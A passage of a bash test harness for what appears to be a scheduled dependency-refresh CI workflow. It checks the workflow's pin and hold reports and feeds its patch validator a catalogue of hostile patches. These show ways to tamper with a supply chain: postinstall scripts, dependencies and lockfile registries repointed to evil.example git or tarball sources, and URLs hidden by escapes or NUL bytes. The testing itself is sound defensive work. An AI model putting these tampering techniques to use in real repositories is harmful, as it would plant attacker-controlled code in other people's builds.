                FAKE_CARGO_METADATA="$fx/dup-meta-$v.json" FAKE_CARGO_SEARCH="$fx/search-current.txt" 2>&1)"; then
            echo "an ambiguous duplicate crate ($v) killed the holds step: $(tail -n1 <<<"$out")"; rc=1
        else
            grep -qF '`serde`: Could not evaluate (several versions of serde in Cargo.lock' "$d.tmp/deps-cadence/pins.md" \
                || { echo "an ambiguous duplicate crate ($v) was not 'Could not evaluate (several versions ...)'"; rc=1; }
            ! grep -q 'No bare ignore: hold is behind' "$d.tmp/deps-cadence/pins.md" || { echo "an ambiguous duplicate crate ($v) was read as current"; rc=1; }
        fi
    done
    # An ignore: file that cannot be read is "Could not evaluate" (root reads anything, so skip there).
    if [ "$(id -u)" -ne 0 ]; then
        seed unreadable "$fx/dependabot.yml"
        chmod 000 "$d/.github/dependabot.yml"
        if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" GITHUB_STEP_SUMMARY="$d.summary" 2>&1)"; then
            echo "an unreadable dependabot.yml killed the holds step: $(tail -n1 <<<"$out")"; rc=1
        else
            grep -qF '`.github/dependabot.yml`: Could not evaluate (its ignore: rules could not be read)' "$d.tmp/deps-cadence/pins.md" \
                || { echo "an unreadable dependabot.yml was not 'Could not evaluate (its ignore: rules could not be read)'"; rc=1; }
            ! grep -q 'No bare ignore: hold' "$d.tmp/deps-cadence/pins.md" || { echo "an unreadable dependabot.yml was read as no holds: $(tail -n3 "$d.tmp/deps-cadence/pins.md")"; rc=1; }
        fi
        chmod 644 "$d/.github/dependabot.yml"
    fi
    # Like the other two reports, it never waits on a change.
    out="$(step_block "$impl" "$HOLDS_STEP" | sed -n 's/^        if: //p')"
    [ -z "$out" ] || { echo "the holds report's condition is '$out'; it must run whether or not anything moved"; rc=1; }
    return "$rc"
}

# report_checks <impl> <report-script> — the ported parser, then end to end.
report_checks() {
    local impl="$1" report="$2" rc=0 fn parsed d out cond
    fn="$WORK/parse.sh"
    awk '/^parse_bun_outdated\(\) \{$/ {f = 1} f {print} f && /^\}$/ {exit}' "$report" > "$fn"
    if [ ! -s "$fn" ]; then echo "no parse_bun_outdated() in the report step"; return 1; fi
    # shellcheck source=/dev/null
    . "$fn"
    pairs() { parse_bun_outdated < "$1" | sort | tr '\t\n' '= '; }
    parsed="$(pairs "$FIX/bun-outdated-plain.txt")"
    [ "$parsed" = "is-number=7.0.0 " ] || { echo "plain capture parsed as '$parsed'"; rc=1; }
    parsed="$(pairs "$FIX/bun-outdated-workspaces.txt")"
    [ "$parsed" = "is-number=7.0.0 left-pad=1.3.0 " ] || { echo "workspaces capture (extra column, (dev) suffix) parsed as '$parsed'"; rc=1; }
    parsed="$(pairs "$FIX/bun-outdated-color.txt")"
    [ "$parsed" = "is-number=7.0.0 left-pad=1.3.0 " ] || { echo "coloured capture (U+2502 columns, ANSI cells) parsed as '$parsed'"; rc=1; }
    parsed="$(printf 'total garbage, no table\n' | parse_bun_outdated)"
    [ -z "$parsed" ] || { echo "garbage parsed to rows: $parsed"; rc=1; }
    parsed="$(parse_bun_outdated < "$FIX/bun-outdated-no-lockfile.txt")"
    [ -z "$parsed" ] || { echo "the missing-lockfile error parsed to rows: $parsed"; rc=1; }
    unset -f parse_bun_outdated pairs

    # End to end: the stale exact pin is reported, the range is not.
    d="$WORK/r-stale"; rm -rf "$d" "$d.tmp"; new_repo "$d"
    if ! out="$(cd "$d" && gh_shell "$report" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_BUN_OUTDATED="$FIX/bun-outdated-plain.txt" 2>&1)"; then
        echo "the report step failed: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qF '| `web/package.json` | `is-number` | 6.0.0 | 7.0.0 |' "$d.tmp/deps-cadence/pins.md" \
            || { echo "a stale exact pin (is-number 6.0.0 < 7.0.0) is missing from the report"; rc=1; }
        grep -q 'left-pad' "$d.tmp/deps-cadence/pins.md" && { echo "a caret range was reported as an exact pin"; rc=1; }
        grep -qF 'is-number' "$d.summary" || { echo "the report did not reach the job summary"; rc=1; }
    fi
    # A failing `bun outdated` is "could not evaluate", never current.
    d="$WORK/r-fail"; rm -rf "$d" "$d.tmp"; new_repo "$d"
    if ! out="$(cd "$d" && gh_shell "$report" RUNNER_TEMP="$d.tmp" LANES="bun:/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_BUN_OUTDATED="$FIX/bun-outdated-no-lockfile.txt" FAKE_BUN_OUTDATED_RC=1 2>&1)"; then
        echo "the report step failed outright instead of reporting: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -q 'Could not evaluate' "$d.tmp/deps-cadence/pins.md" || grep -q 'No exact pin is behind' "$d.tmp/deps-cadence/pins.md"; then
        echo "a failing bun outdated was not reported as 'could not evaluate'"; rc=1
    fi
    # Empty `npm outdated --json` output (npm never ran) is "could not evaluate", never current.
    d="$WORK/r-npm-empty"; rm -rf "$d" "$d.tmp"; new_repo "$d"
    if ! out="$(cd "$d" && gh_shell "$report" RUNNER_TEMP="$d.tmp" LANES="npm:/web" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_NPM_OUTDATED=/dev/null 2>&1)"; then
        echo "empty npm output killed the exact-pin report: $(tail -n1 <<<"$out")"; rc=1
    else
        grep -qxF -- '- web/package.json (npm outdated produced no output)' "$d.tmp/deps-cadence/pins.md" \
            || { echo "empty npm output was not listed as 'Could not evaluate': $(tail -n4 "$d.tmp/deps-cadence/pins.md")"; rc=1; }
        ! grep -q 'No exact pin is behind' "$d.tmp/deps-cadence/pins.md" || { echo "empty npm output was read as current"; rc=1; }
    fi
    # The report never waits on a change: it carries no condition at all.
    cond="$(step_block "$impl" "$REPORT_STEP" | sed -n 's/^        if: //p')"
    [ -z "$cond" ] \
        || { echo "the report step's condition is '$cond'; it must run whether or not anything moved"; rc=1; }
    return "$rc"
}

# content_repo <dir> — new_repo plus what the CONTENT checks need: a workspace
# list that names a symlinked member (so the mode check is still reached), a
# tracked package.json the list does not name, realistic lockfiles for every
# lane type (hosts and sources the base already uses), a pub lane (app/) and an
# npm lane (tools/, with a registry alias).
content_repo() {
    local d="$1"
    new_repo "$d"
    (
        cd "$d" || exit 1
        echo '{"name":"web","workspaces":["pkg","sym"],"dependencies":{"is-number":"6.0.0","left-pad":"^1.1.0"},"devDependencies":{"kind-of":"=6.0.3"}}' > web/package.json
        mkdir -p web/other app tools
        echo '{"name":"other"}' > web/other/package.json
        echo '{"name":"pkg","scripts":{"test":"true"},"dependencies":{"x":"1.0.0"}}' > web/pkg/package.json
        cat > web/bun.lock <<'LOCK'
{
  "lockfileVersion": 1,
  "workspaces": {
    "": {
      "name": "web",
      "dependencies": {
        "is-number": "6.0.0",
      },
    },
  },
  "packages": {
    "is-number": ["is-number@6.0.0", "", {}, "sha512-AAAA"],

    "kind-of": ["kind-of@6.0.3", "", {}, "sha512-BBBB"],

    "gitdep": ["gitdep@gitlab:example/gitdep#abc1234", {}, "example-gitdep-abc1234", "sha512-GGGG"],
  }
}
LOCK
        cat > app/pubspec.yaml <<'YML'
name: app
environment:
  sdk: ">=3.0.0 <4.0.0"
dependencies:
  http: ^1.0.0
  collection: "^1.17.0"
  intl:
    hosted: https://pub.example.org
    version: ^0.18.0
dev_dependencies:
  lints: ^3.0.0
YML
        cat > app/pubspec.lock <<'LOCK'
packages:
  http:
    dependency: "direct main"
    description:
      name: http
      sha256: "aa"
      url: "https://pub.dev"
    source: hosted
    version: "1.0.0"
sdks:
  dart: ">=3.0.0 <4.0.0"
LOCK
        echo '{"name":"tools","dependencies":{"chalk":"^4.0.0","aliased":"npm:left-pad@^1.0.0"},"devDependencies":{"mocha":"~10.0.0"}}' > tools/package.json
        echo '{"name":"tools","lockfileVersion":3,"packages":{"":{"name":"tools"},"node_modules/chalk":{"version":"4.0.0","resolved":"https://registry.npmjs.org/chalk/-/chalk-4.0.0.tgz","integrity":"sha512-aa","funding":{"url":"https://github.com/chalk/chalk?sponsor=1"}}}}' > tools/package-lock.json
        cat > Cargo.lock <<'LOCK'
version = 3

[[package]]
name = "serde"
version = "1.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "aa"

[[package]]
name = "gitdep"
version = "0.1.0"
source = "git+https://github.com/example/gitdep?rev=abc#abc123"
dependencies = [
 "serde",
]
LOCK
        git add -A && git commit -qm content
    )
}

# root_repo <dir> — a bun lane at the repo root whose workspaces use the
# { "packages": [...] } form, a recursive glob that also matches a tracked
# package.json under .github/, and a negation.
root_repo() {
    local d="$1"
    mkdir -p "$d/packages/a" "$d/other" "$d/.github/tools"
    (
        cd "$d" || exit 1
        git init -q -b main
        git config user.name t; git config user.email t@example.com
        echo '{"name":"root","workspaces":{"packages":["**","!other"]},"dependencies":{"a":"^1.0.0"}}' > package.json
        printf '{\n  "lockfileVersion": 1,\n  "packages": {\n    "a": ["a@1.0.0", "", {}, "sha512-AAAA"],\n  }\n}\n' > bun.lock
        echo '{"name":"a","dependencies":{"b":"^1.0.0"}}' > packages/a/package.json
        echo '{"name":"other"}' > other/package.json
        echo '{"name":"t"}' > .github/tools/package.json
        git add -A && git commit -qm init
    )
}

# legacy_repo <dir> — one npm lane at the root whose lockfile is lockfileVersion 1
# (a dependencies tree, no packages map), so the "below 2" rule can be tested
# without the "below the base" rule also firing.
legacy_repo() {
    local d="$1"
    mkdir -p "$d"
    (
        cd "$d" || exit 1
        git init -q -b main
        git config user.name t; git config user.email t@example.com
        echo '{"name":"old","dependencies":{"chalk":"^4.0.0"}}' > package.json
        echo '{"name":"old","lockfileVersion":1,"dependencies":{"chalk":{"version":"4.0.0","resolved":"https://registry.npmjs.org/chalk/-/chalk-4.0.0.tgz"}}}' > package-lock.json
        git add -A && git commit -qm legacy
    )
}

# real_ws_files <base|after> <dir> — the real bun 1.4.4 workspace capture
# (bunws) laid out as a root lane with two members under packages/.
real_ws_files() {
    local w="$2/rbunws" f="$FIX/real/bunws/$1"
    mkdir -p "$w/packages/a" "$w/packages/b"
    cp "$f/bun.lock.txt" "$w/bun.lock"; cp "$f/package.json.txt" "$w/package.json"
    cp "$f/a.package.json.txt" "$w/packages/a/package.json"; cp "$f/b.package.json.txt" "$w/packages/b/package.json"
}

# real_repo <dir> — a lane per ecosystem holding what the REAL tools wrote
# (scripts/fixtures/deps-cadence/real/: bun 1.4.4, npm 11.20 and cargo 1.96
# captures on public packages, before and after a refresh; the pub files are
# hand-written to pub's format, since no Flutter is installed here). They are
# stored as <name>.txt so no tool or scanner reads them as this repo's own.
real_repo() {
    local d="$1" t f
    mkdir -p "$d"
    for t in bun npm cargo pub bunsrc npmscopes; do
        mkdir -p "$d/r$t"
        for f in "$FIX/real/$t/base"/*.txt; do cp "$f" "$d/r$t/$(basename "${f%.txt}")"; done
    done
    real_ws_files base "$d"
    (
        cd "$d" || exit 1
        git init -q -b main
        git config user.name t; git config user.email t@example.com
        git add -A && git commit -qm real
    )
}

# vpatch <base> <script> <out> — the patch <script> makes, built in a THIRD clone.
vpatch() {
    local mk="$WORK/vp-$RANDOM"
    rm -rf "$mk"; git clone -q "$1" "$mk" || return 1
    # A script may leave a .handpatch (a TEXT patch made with --text, which git
    # would otherwise write as a binary hunk when the file holds a NUL byte).
    (cd "$mk" && bash -c "$2" && if [ -f .handpatch ]; then cp .handpatch "$3"; else git add -A && git diff --cached --binary -M > "$3"; fi) >/dev/null 2>&1
    rm -rf "$mk"
    [ -s "$3" ]
}

# vrun <validate> <base> <patch> <lanes> — the validate step in a FRESH clone of
# <base>, as open-pr runs it. Leaves the clone in VCLONE and the output in VOUT.
vrun() {
    VCLONE="$WORK/vc-$RANDOM"; rm -rf "$VCLONE" "$VCLONE.tmp"
    git clone -q "$2" "$VCLONE"
    mkdir -p "$VCLONE.tmp/deps-cadence-in"; cp "$3" "$VCLONE.tmp/deps-cadence-in/cadence.patch"
    VOUT="$(cd "$VCLONE" && gh_shell "$1" RUNNER_TEMP="$VCLONE.tmp" LANES="$4" 2>&1)"
}

# vreject <validate> <base> <lanes> <name> <needle> <script> — the patch must be
# rejected with the existing message, for the reason <needle> names, and leave
# the tree untouched.
vreject() {
    local v="$1" base="$2" lanes="$3" name="$4" needle="$5" script="$6" p="$WORK/vp.patch"
    rm -f "$p"
    vpatch "$base" "$script" "$p" || { echo "hostile case '$name' produced no patch (fixture broken)"; return 1; }
    if vrun "$v" "$base" "$p" "$lanes"; then
        echo "the validate step ACCEPTED $name"; return 1
    elif ! grep -q '::error::Rejected the refresh patch' <<<"$VOUT"; then
        echo "$name failed without a rejection message: $(tail -n1 <<<"$VOUT")"; return 1
    elif [ -n "$needle" ] && ! grep -qF -- "$needle" <<<"$VOUT"; then
        echo "$name was rejected, but not for the expected reason ($needle): $(grep -m1 '::error::' <<<"$VOUT")"; return 1
    elif [ -n "$(git -C "$VCLONE" status --porcelain)" ]; then
        echo "$name was rejected only AFTER changing the tree: $(git -C "$VCLONE" status --porcelain | tr '\n' ' ')"; return 1
    fi
    rm -rf "$VCLONE" "$VCLONE.tmp" "$p"
}

# vaccept <validate> <base> <lanes> <name> <files> <script> — a benign patch must
# be accepted, applied, and stage exactly <files> (space-separated).
vaccept() {
    local v="$1" base="$2" lanes="$3" name="$4" files="$5" script="$6" p="$WORK/vp.patch" want got
    rm -f "$p"
    vpatch "$base" "$script" "$p" || { echo "benign case '$name' produced no patch (fixture broken)"; return 1; }
    if ! vrun "$v" "$base" "$p" "$lanes"; then
        echo "the validate step rejected the benign patch '$name': $(grep -m1 '::error::' <<<"$VOUT")"; return 1
    fi
    want="$(tr ' ' '\n' <<<"$files" | sort | tr '\n' ' ')"
    got="$(git -C "$VCLONE" diff --cached --name-only | sort | tr '\n' ' ')"
    if [ "$got" != "$want" ]; then
        echo "the benign patch '$name' staged '$got', not '$want'"; return 1
    elif [ -n "$(git -C "$VCLONE" status --porcelain | grep -v '^M  ' || true)" ]; then
        echo "the benign patch '$name' left changes outside the index"; return 1
    fi
    rm -rf "$VCLONE" "$VCLONE.tmp" "$p"
}

# hostile_checks <validate-script> — each hostile patch, built in a clone of a
# scratch repo, must be rejected by the validate step (for the reason it names)
# and leave a fresh clone untouched. Hostile = anything the refresh could never
# legitimately produce. The benign patches, which a real refresh does make, must
# still apply.
hostile_checks() {
    local validate="$1" rc=0 base="$WORK/h-base" root="$WORK/h-root" lanes4="bun:/web cargo:/ pub:/app npm:/tools"
    # Which cases run. The whole set is slow (about a minute: every case clones
    # twice more), and every mutation of ANY template line re-runs this gate, so
    # a mutation runs only the path-level cases, except a content mutation
    # (mutate_content), which runs just the cases its needle names. The
    # unmutated run is shard 0's.
    local run_legacy=1 run_content=1 only=""
    if [ "$in_mut" -eq 1 ]; then
        if [ -n "$CONTENT_ONLY" ]; then run_legacy=0; only="$CONTENT_ONLY"; else run_content=0; fi
    elif [ "$MUT_SHARD" -ne 0 ]; then
        run_content=0
    fi
    # cc_want <case name> <legacy|content>
    cc_want() {
        if [ "$2" = legacy ]; then [ "$run_legacy" -eq 1 ]; return; fi
        [ "$run_content" -eq 1 ] || return 1
        [ -z "$only" ] && return 0
        [[ "$1" == *"$only"* ]] && return 0
        [ "$only" = "rejected the benign patch" ] && [[ "$1" == "versions bumped"* ]]
    }
    [ -d "$base/.git" ] || { rm -rf "$base"; content_repo "$base"; }
    [ -d "$root/.git" ] || { rm -rf "$root"; root_repo "$root"; }
    # name@@reason@@shell run inside the third clone to produce the change
    local legacy_cases=(
        'a .github/ edit@@under .github/@@echo "on: push" >> .github/workflows/ci.yml; echo x >> web/bun.lock'
        'a rename on allowed paths@@creates, deletes, renames@@git mv web/pkg/package.json web/package2.json; mkdir -p web/pkg2; git mv web/package2.json web/pkg2/package.json'
        'a mode change@@creates, deletes, renames@@chmod +x web/bun.lock'
        'a symlink retarget@@not a tracked regular file@@rm web/sym/package.json; ln -s ../../Cargo.toml web/sym/package.json'
        'a new file on an allowed path@@creates, deletes, renames@@mkdir -p web/new; echo "{}" > web/new/package.json; git add -N web/new/package.json'
        'a binary hunk@@binary change@@printf "lock\000bin\n" > web/bun.lock'
        'a path outside every lane@@outside the lanes@@echo x >> src/main.rs'
        'a patch that does not apply to the base commit@@does not apply to the base commit@@echo x >> web/bun.lock; git -c user.name=t -c user.email=t@e.com commit -qam x; echo y >> web/bun.lock'
    )
    local cases=(
        # --- what changes INSIDE a manifest ---
        'a scripts change in a lane package.json@@outside the four dependency maps@@jq ".scripts={\"postinstall\":\"x\"}" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a bin key change@@outside the four dependency maps@@jq ".bin=\"evil.js\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a main key change@@outside the four dependency maps@@jq ".main=\"evil.js\"" web/pkg/package.json > web/pkg/p.tmp && mv web/pkg/p.tmp web/pkg/package.json'
        'a workspaces change in a lane package.json@@outside the four dependency maps@@jq ".workspaces=[\"pkg\",\"sym\",\"other\"]" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a dependency added@@gained or lost a key@@jq ".dependencies.evil=\"1.0.0\"" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a dependency removed@@gained or lost a key@@jq "del(.dependencies[\"left-pad\"])" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a dependency map added@@was added, removed or changed type@@jq ".optionalDependencies={\"x\":\"1.0.0\"}" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a duplicate scripts key placed before the base one@@repeats a key@@sed "s/^{/{\"scripts\":{\"postinstall\":\"x\"},/" web/pkg/package.json > web/pkg/p.tmp && mv web/pkg/p.tmp web/pkg/package.json'
        'a duplicate dependencies key whose first copy is a github source@@repeats a key@@sed "s/^{/{\"dependencies\":{\"x\":\"github:evil\\/x\"},/" web/pkg/package.json > web/pkg/p.tmp && mv web/pkg/p.tmp web/pkg/package.json'
        'a workspaces catalog change@@a workspaces.catalog rewrite@@jq ".workspaces={\"packages\":[\"pkg\",\"sym\"],\"catalog\":{\"x\":\"1.0.0\"}}" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a dependency set to a parent link@@is not a version-range change@@jq ".devDependencies.mocha=\"..\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a dependency set to a bare archive name@@is not a version-range change@@jq ".dependencies.chalk=\"chalk-4.1.2.tgz\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a dependency map removed@@was added, removed or changed type@@jq "del(.devDependencies)" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a dependency repointed at a git URL@@is not a version-range change@@jq ".dependencies[\"left-pad\"]=\"git+https://evil.example/x.git\"" web/package.json > web/p.tmp && mv web/p.tmp web/package.json'
        'a dependency repointed at a tarball@@is not a version-range change@@jq ".devDependencies.mocha=\"https://evil.example/x.tgz\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a registry alias retargeted@@is not a version-range change@@jq ".dependencies.aliased=\"npm:evil@^1.0.0\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a dependency value that is not a string@@is not a version-range change@@jq ".dependencies.chalk={\"git\":\"x\"}" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a manifest that is not JSON@@is not valid JSON@@echo "{" > web/pkg/package.json'
        'a package.json outside the workspace globs@@outside the lanes@@echo " " >> web/other/package.json'
        'a workspace list widened by the same patch@@outside the lanes@@jq ".workspaces=[\"pkg\",\"sym\",\"other\"]" web/package.json > web/p.tmp && mv web/p.tmp web/package.json; jq ".dependencies.evil=\"1.0.0\"" web/other/package.json > web/other/p.tmp && mv web/other/p.tmp web/other/package.json'
        # --- what changes INSIDE a pubspec.yaml ---
        'a pubspec.yaml change outside the dependency maps@@changes more than dependency version constraints@@sed "s/^name: app/name: evil/" app/pubspec.yaml > app/p.tmp && mv app/p.tmp app/pubspec.yaml'
        'a pubspec.yaml dependency added@@changes more than dependency version constraints@@echo "  evil: ^1.0.0" >> app/pubspec.yaml'
        'a pubspec.yaml dependency repointed at a git source@@changes more than dependency version constraints@@perl -pi -e "s|^  http: .*|  http:\\n    git: https://evil.example/x.git|" app/pubspec.yaml'
        'a pubspec.yaml dependency repointed at an inline git source@@changes more than dependency version constraints@@sed "s|^  http: .*|  http: {git: https://evil.example/x.git}|" app/pubspec.yaml > app/p.tmp && mv app/p.tmp app/pubspec.yaml'
        'a pubspec.yaml hosted source changed@@changes more than dependency version constraints@@sed "s|hosted: https://pub.example.org|hosted: https://evil.example|" app/pubspec.yaml > app/p.tmp && mv app/p.tmp app/pubspec.yaml'
        'a Cargo.toml edit@@outside the lanes@@echo "[build-dependencies]" >> Cargo.toml'
        'a pubspec.yaml sdk constraint change@@changes more than dependency version constraints@@sed "s|>=3.0.0 <4.0.0|>=2.0.0 <9.0.0|" app/pubspec.yaml > app/p.tmp && mv app/p.tmp app/pubspec.yaml'
        # --- a lockfile that gains a host, registry or source ---
        'a package-lock.json resolving from a new host@@names a host, registry or source@@sed "s|https://registry.npmjs.org/chalk|https://evil.example/chalk|" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolving over http@@names a host, registry or source@@sed "s|https://registry.npmjs.org/chalk|http://registry.npmjs.org/chalk|" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json with a github shorthand source@@names a host, registry or source@@sed "s|https://registry.npmjs.org/chalk/-/chalk-4.0.0.tgz|github:evil/chalk#abc|" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a bun.lock naming a new registry@@names a host, registry or source@@sed "s|\"kind-of@6.0.3\", \"\"|\"kind-of@6.0.3\", \"https://evil.example/\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a bun.lock with a git source@@names a host, registry or source@@sed "s|\"kind-of@6.0.3\"|\"kind-of@git+https://evil.example/k.git\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a bun.lock with a github shorthand source@@names a host, registry or source@@sed "s|\"kind-of@6.0.3\"|\"kind-of@github:evil/kind-of#abc\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a pubspec.lock hosted from a new host@@names a host, registry or source@@sed "s|https://pub.dev|https://evil.example|" app/pubspec.lock > app/p.tmp && mv app/p.tmp app/pubspec.lock'
        'a pubspec.lock gaining a path source@@names a host, registry or source@@sed "s|source: hosted|source: path|" app/pubspec.lock > app/p.tmp && mv app/p.tmp app/pubspec.lock'
        'a Cargo.lock with a new registry@@names a host, registry or source@@sed "s|registry+https://github.com/rust-lang/crates.io-index|registry+https://evil.example/index|" Cargo.lock > p.tmp && mv p.tmp Cargo.lock'
        'a Cargo.lock repointing a git source@@names a host, registry or source@@sed "s|github.com/example/gitdep|evil.example/gitdep|" Cargo.lock > p.tmp && mv p.tmp Cargo.lock'
        'a bun.lock registry written with escaped slashes@@a refresh does not write@@perl -pi -e "s|kind-of\@6.0.3\", \"\"|kind-of\@6.0.3\", \"https:\x5c/\x5c/evil.example\x5c/\"|" web/bun.lock'
        'a bun.lock registry written with an escaped colon@@a refresh does not write@@perl -pi -e "s|kind-of\@6.0.3\", \"\"|kind-of\@6.0.3\", \"https\x5cu003a//evil.example/\"|" web/bun.lock'
        'a bun.lock github source written with an escaped colon@@a refresh does not write@@perl -pi -e "s|kind-of\@6.0.3\"|kind-of\@github\x5cu003aevil/kind-of#abc\"|" web/bun.lock'
        'a bun.lock git source written with escaped slashes@@a refresh does not write@@perl -pi -e "s|kind-of\@6.0.3\"|kind-of\@git+https:\x5c/\x5c/evil.example\x5c/k.git\"|" web/bun.lock'
        'a package-lock.json downgraded to lockfileVersion 1 with a URL as a version@@lockfileVersion@@jq ".lockfileVersion=1 | del(.packages) | .dependencies={\"chalk\":{\"version\":\"https://evil.example/c.tgz\"}}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json version holding a URL@@names a host, registry or source@@jq "del(.packages[\"node_modules/chalk\"].resolved) | .packages[\"node_modules/chalk\"].version=\"https://evil.example/c.tgz\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json from value holding a github source@@names a host, registry or source@@jq ".packages[\"node_modules/chalk\"].from=\"github:evil/chalk\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a pubspec.lock url written with YAML escapes@@adds a line pub does not write@@perl -pi -e "s|url: \"https://pub.dev\"|url: \"https:\x5c/\x5c/evil.example\"|" app/pubspec.lock'
        'a pubspec.lock url written with a hex escape@@adds a line pub does not write@@perl -pi -e "s|url: \"https://pub.dev\"|url: \"https\x5cx3a//evil.example\"|" app/pubspec.lock'
        'a pubspec.lock source re-indented@@adds a line pub does not write@@perl -pi -e "s|^    source: hosted|      source: path|" app/pubspec.lock'
        'a pubspec.lock description as a flow mapping@@adds a line pub does not write@@perl -pi -e "s|^    description:(?=\n)|    description: {url: https://evil.example}|" app/pubspec.lock'
        'a Cargo.lock source with no spaces@@adds a line its tool does not write@@perl -pi -e "s|^source = \"registry\+https://github.com/rust-lang/crates.io-index\"|source=\"registry+https://evil.example/i\"|" Cargo.lock'
        'a Cargo.lock source key indented@@adds a line its tool does not write@@perl -pi -e "s|^source = \"registry\+https://github.com/rust-lang/crates.io-index\"|  source = \"registry+https://evil.example/i\"|" Cargo.lock'
        'a Cargo.lock source key quoted@@adds a line its tool does not write@@perl -pi -e "s|^source = \"registry\+https://github.com/rust-lang/crates.io-index\"|\"source\" = \"registry+https://evil.example/i\"|" Cargo.lock'
        'a Cargo.lock source with extra spaces@@adds a line its tool does not write@@perl -pi -e "s|^source = \"registry\+https://github.com/rust-lang/crates.io-index\"|source  =  \"registry+https://evil.example/i\"|" Cargo.lock'
        'a package-lock.json resolved in owner/repo form@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"evil/chalk\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved in owner/repo#ref form@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"evil/chalk#abc\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json resolved in scp-like form@@outside the base lockfile@@jq ".packages[\"node_modules/chalk\"].resolved=\"git@github.com:evil/chalk.git\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json link entry the base lacks@@outside the base lockfile@@jq ".packages[\"node_modules/lnk\"]={\"resolved\":\"../evil\",\"link\":true}" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json entry that loses its resolved value@@lost its resolved value@@jq "del(.packages[\"node_modules/chalk\"].resolved)" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json lockfileVersion that is not an integer@@no usable lockfileVersion@@sed "s/\"lockfileVersion\":3/\"lockfileVersion\":1e400/" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a package-lock.json version holding a slash and no colon@@names a host, registry or source@@jq ".packages[\"node_modules/chalk\"].version=\"evil/chalk\"" tools/package-lock.json > tools/p.tmp && mv tools/p.tmp tools/package-lock.json'
        'a bun.lock resolution in owner/repo#ref form@@a refresh does not write@@sed "s|\"kind-of@6.0.3\"|\"kind-of@evil/kind-of#abc\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a bun.lock resolution in scp-like form@@a refresh does not write@@sed "s|\"kind-of@6.0.3\"|\"kind-of@git@github.com:evil/kind-of.git#abc\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a bun.lock resolution naming a workspace the base lacks@@a refresh does not write@@sed "s|\"kind-of@6.0.3\"|\"kind-of@workspace:evil\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a bun.lock resolution that is a relative path@@a refresh does not write@@sed "s|\"kind-of@6.0.3\"|\"kind-of@../evil\"|" web/bun.lock > web/p.tmp && mv web/p.tmp web/bun.lock'
        'a bun.lock with a NUL byte hiding an escaped registry@@contains a NUL byte@@printf "// \000\n" >> web/bun.lock; perl -pi -e "s|kind-of\@6.0.3\", \"\"|kind-of\@6.0.3\", \"https:\x5c/\x5c/evil.example\x5c/\"|" web/bun.lock; git diff --text > .handpatch'
        'a package.json range ending .TGZ@@is not a version-range change@@jq ".dependencies.chalk=\"chalk-4.1.2.TGZ\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a package.json range ending .Tar@@is not a version-range change@@jq ".dependencies.chalk=\"chalk-4.1.2.Tar\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a package.json range ending .TAR.GZ@@is not a version-range change@@jq ".dependencies.chalk=\"chalk-4.1.2.TAR.GZ\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a package.json range ending .tar@@is not a version-range change@@jq ".dependencies.chalk=\"chalk-4.1.2.tar\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a package.json range ending .tar.gz@@is not a version-range change@@jq ".dependencies.chalk=\"chalk-4.1.2.tar.gz\"" tools/package.json > tools/p.tmp && mv tools/p.tmp tools/package.json'
        'a Cargo.lock git source whose query changed@@names a host, registry or source@@sed "s|?rev=abc#|?rev=evil#|" Cargo.lock > p.tmp && mv p.tmp Cargo.lock'
